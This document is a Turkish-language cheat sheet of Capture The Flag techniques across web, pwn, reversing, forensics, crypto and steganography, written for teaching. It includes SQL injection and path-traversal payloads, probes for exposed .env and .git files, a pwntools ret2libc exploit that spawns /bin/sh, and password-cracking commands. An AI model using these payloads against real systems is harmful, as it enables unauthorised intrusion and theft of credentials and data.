# 🏁 CTF Teknikleri

> Capture The Flag yarışmalarında kullanılan teknikler: web, pwn, reversing, forensics, crypto ve stego kategorileri.

---

## 📖 CTF Nedir?

```text
Capture The Flag — Siber güvenlik yarışması.
Hedef: Sistemlerdeki "flag" değerini bulmak.

Format:
  flag{bu_bir_bayrak_degeridir}
  CTF{bul_beni_123}
  HTB{hackthebox_bayragi}

Kategoriler:
  Web        → Web açıkları, SQL, XSS, SSRF
  Pwn        → Buffer overflow, format string, ROP
  Reversing  → Binary analiz, tersine mühendislik
  Forensics  → Disk, bellek, ağ, dosya analizi
  Crypto     → Şifreleme kırma, matematik
  OSINT      → Açık kaynak istihbarat
  Misc       → Her kategori dışı
  Stego      → Steganografi
```

---

## 🌐 Web CTF Teknikleri

```bash
# Hızlı keşif
curl -s http://hedef/ | grep -iE "flag|ctf|hidden"
curl -s http://hedef/robots.txt
curl -s http://hedef/.git/HEAD           # Git repo sızdırılmış?
curl -s http://hedef/.env               # Env değişkenleri
curl -s http://hedef/backup.zip         # Yedek dosya
curl -v http://hedef/                   # Header'lar (X-Flag gibi)

# Source code inceleme
curl -s http://hedef/ | grep -iE "<!--.*-->"   # HTML yorum
curl -s http://hedef/js/app.js | grep -iE "api|key|secret|flag"

# Dizin keşfi
gobuster dir -u http://hedef/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://hedef/FUZZ

# Cookie manipülasyonu
# Base64 decode et
echo "dXNlcj1hZG1pbg==" | base64 -d
# JWT analiz: https://jwt.io

# SQL Injection
' OR 1=1--
' UNION SELECT 1,2,flag FROM flags--
sqlmap -u "http://hedef/?id=1" --dump

# LFI → Flag oku
http://hedef/?page=../../../../etc/passwd
http://hedef/?page=../../../../flag.txt
```

---

## 💥 Pwn CTF Teknikleri

```python
from pwn import *

# Bağlan
p = remote('ctf.hedef.com', 1337)

# Buffer overflow offset bul
p.sendline(cyclic(200))
# GDB'de crash → cyclic -l EIP_değeri

# Basit ret2win
exe = ELF('./program')
win_addr = exe.symbols['win']

payload = b'A' * 72           # Offset
payload += p64(win_addr)      # win() adresi

p.sendline(payload)
p.interactive()

# ret2libc
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
rop = ROP(exe)

# puts() ile libc leak
rop.puts(exe.got['puts'])
rop.main()

p.sendline(b'A'*72 + rop.chain())
leak = u64(p.recvline()[:6].ljust(8, b'\x00'))
libc.address = leak - libc.symbols['puts']

# System("/bin/sh")
rop2 = ROP(libc)
rop2.system(next(libc.search(b'/bin/sh')))
p.sendline(b'A'*72 + rop2.chain())
p.interactive()
```

---

## 🔬 Reversing CTF Teknikleri

```bash
# İlk adımlar
file program
strings program | grep -iE "ctf|flag|{|}"
strings program | grep "CTF{"
xxd program | grep -a "CTF"

# Dinamik analiz
strace ./program
ltrace ./program
./program "test" 2>&1

# Şüpheli karşılaştırmalar
# GDB: break strcmp → info registers
gdb ./program
(gdb) catch syscall
(gdb) run

# Python ile brute-force (karakter karakter)
import subprocess
flag = "CTF{"
chars = string.printable
for i in range(20):
    for c in chars:
        result = subprocess.run(['./program', flag + c], capture_output=True)
        if b'correct' in result.stdout or result.returncode == 0:
            flag += c
            break

# Ghidra ile analiz
# main() fonksiyonunu bul
# strcmp / memcmp çağrısını ara
# Karşılaştırılan string'i bul
```

---

## 🔍 Forensics CTF Teknikleri

```bash
# Dosya türü ve gizli içerik
file supheli
binwalk supheli                    # Gömülü dosyalar
foremost -i supheli -o /cikti/    # Dosya kurtarma
xxd supheli | head -20             # Hex dump

# Resim analizi
exiftool resim.jpg                 # Metadata
zsteg resim.png                    # LSB steganografi
steghide extract -sf resim.jpg    # Steghide
strings resim.jpg | grep "CTF"

# PCAP analizi
tshark -r trafik.pcap -Y "http" -T fields -e http.file_data
tshark -r trafik.pcap --export-objects http,/cikti/
strings trafik.pcap | grep "CTF"
tshark -r trafik.pcap -Y "data" -T fields -e data.data | xxd

# Disk imajı
binwalk -e disk.img
mount -o loop,offset=512 disk.img /mnt/ctf
strings disk.img | grep "CTF{"
fls -r disk.img | grep -v "^r/r 0"    # Silinmiş dosyalar

# Bellek analizi
python3 vol.py -f mem.raw windows.pslist
python3 vol.py -f mem.raw windows.cmdline
strings mem.raw | grep "CTF{"
python3 vol.py -f mem.raw windows.dumpfiles --pid 1234
```

---

## 🔐 Crypto CTF Teknikleri

```python
# Klasik şifreler
# Sezar
from itertools import cycle
def sezar_coz(metin):
    for n in range(26):
        print(n, ''.join(chr((ord(c)-65+n)%26+65) if c.isalpha() else c for c in metin.upper()))

# Vigenère
# Kasiski testi ile anahtar uzunluğu bul

# ROT13 (özel Sezar)
import codecs
codecs.encode('SIFRELI METIN', 'rot_13')

# XOR
def xor_kir(sifreli, anahtar):
    return bytes([b ^ anahtar for b in sifreli])

for k in range(256):
    sonuc = xor_kir(sifreli_bytes, k)
    if b'CTF' in sonuc:
        print(f"Anahtar={k}: {sonuc}")

# RSA küçük e saldırısı (e=3, büyük olmayan m)
# Wiener saldırısı (küçük d)
# RSA LSB Oracle

# Base64 / Hex
import base64
base64.b64decode("Q1RGe3NlY3JldH0=")
bytes.fromhex("4354467b73656372657474ffd9")

# Fernet, AES-CTR
from cryptography.fernet import Fernet
# Anahtarı bul / kır

# CyberChef (online araç)
# https://cyberchef.io
# Base64 → XOR → ROT13 → Hex → Flag!
```

---

## 🎨 Stego CTF Teknikleri

```bash
# Görsel
zsteg -a resim.png                 # Tüm kanallar
zsteg -E "b1,rgb,lsb,xy" resim.png
steghide extract -sf resim.jpg -p "parola"
stegcracker resim.jpg rockyou.txt  # Parola kır

# Ses
# Sonic Visualizer → Spectrogram → Görünmez frekans
# Audacity → Spectrum analizi

# PDF
pdfimages -all supheli.pdf /cikti/
pdftotext supheli.pdf -            # Gizli metin

# Beyaz boşluk steganografisi
cat -A dosya.txt | grep -P "\s$"   # Satır sonu boşluk
stegsnow -C dosya.txt              # SNOW stego

# LSB manuel
python3 -c "
from PIL import Image
img = Image.open('resim.png')
pixels = list(img.getdata())
bits = [px[0] & 1 for px in pixels[:100]]
chars = [chr(int(''.join(map(str,bits[i:i+8])),2)) for i in range(0,len(bits),8)]
print(''.join(chars))
"
```

---

## 🎯 CTF Araç Kutusu

```bash
# Genel
CyberChef          # https://cyberchef.io (online, her şey)
dcode.fr           # https://www.dcode.fr (şifre çözme)
crackstation.net   # Hash kırma (online)

# Web
Burp Suite, sqlmap, gobuster, ffuf

# Crypto
python3, SageMath, hashcat

# Reversing
Ghidra, radare2, gdb+pwndbg, strings, ltrace/strace

# Forensics
binwalk, foremost, volatility3, tshark, exiftool

# Stego
zsteg, steghide, stegcracker, Sonic Visualizer

# Pwn
pwntools, ROPgadget, gdb+pwndbg

# CTF platformları
HackTheBox    : https://www.hackthebox.com
TryHackMe     : https://tryhackme.com
PicoCTF       : https://picoctf.org
CTFtime       : https://ctftime.org
```

---

## 🎯 Özet

```diff
+ strings / xxd / binwalk → Her CTF dosyasında ilk kontrol
+ CyberChef tek durak → Base64, XOR, ROT, Hex decode
+ zsteg PNG/BMP, steghide JPEG için LSB stego aracı
+ pwntools CTF pwn kategorisinde hayat kurtarır
+ Ghidra decompiler reversing'i çok kolaylaştırır
+ Forensics'te PCAP → tshark, bellek → volatility, disk → binwalk
+ Web'de kaynak kodu, robots.txt, .git/, .env her zaman ilk bak
+ RSA e=3 ve küçük mesaj → küp kök alma ile kırılabilir
```
